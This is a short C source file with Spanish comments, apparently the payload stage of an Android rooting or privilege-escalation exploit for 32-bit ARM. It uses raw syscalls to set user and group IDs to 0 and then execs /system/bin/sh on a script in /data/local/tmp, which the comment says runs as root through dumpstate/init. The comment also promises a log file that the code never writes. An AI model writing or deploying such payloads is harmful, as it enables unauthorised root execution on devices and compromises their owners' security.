/* Ejecuta /data/local/tmp/cmd.sh como root (via dumpstate/init).
 * Deja constancia en /data/local/tmp/root.log */
#define SYS_exit    1
#define SYS_write   4
#define SYS_open    5
#define SYS_read    3
#define SYS_close   6
#define SYS_chmod   15
#define SYS_geteuid 49
#define SYS_execve  11
#define SYS_setuid32 213
#define SYS_setgid32 214

static long sc3(long n, long a, long b, long c)
{
    register long r7 __asm__("r7") = n;
    register long r0 __asm__("r0") = a;
    register long r1 __asm__("r1") = b;
    register long r2 __asm__("r2") = c;
    __asm__ volatile("svc #0" : "+r"(r0) : "r"(r7), "r"(r1), "r"(r2) : "memory");
    return r0;
}

void _start(void)
{
    static char sh[]   = "/system/bin/sh";
    static char script[] = "/data/local/tmp/cmd.sh";
    static char env0[] = "PATH=/sbin:/vendor/bin:/system/sbin:/system/bin:/system/xbin";
    static char *argv[] = { sh, script, 0 };
    static char *envp[] = { env0, 0 };
    sc3(SYS_setgid32, 0, 0, 0);
    sc3(SYS_setuid32, 0, 0, 0);
    sc3(SYS_execve, (long)sh, (long)argv, (long)envp);
    sc3(SYS_exit, 1, 0, 0);
    for (;;) ;
}
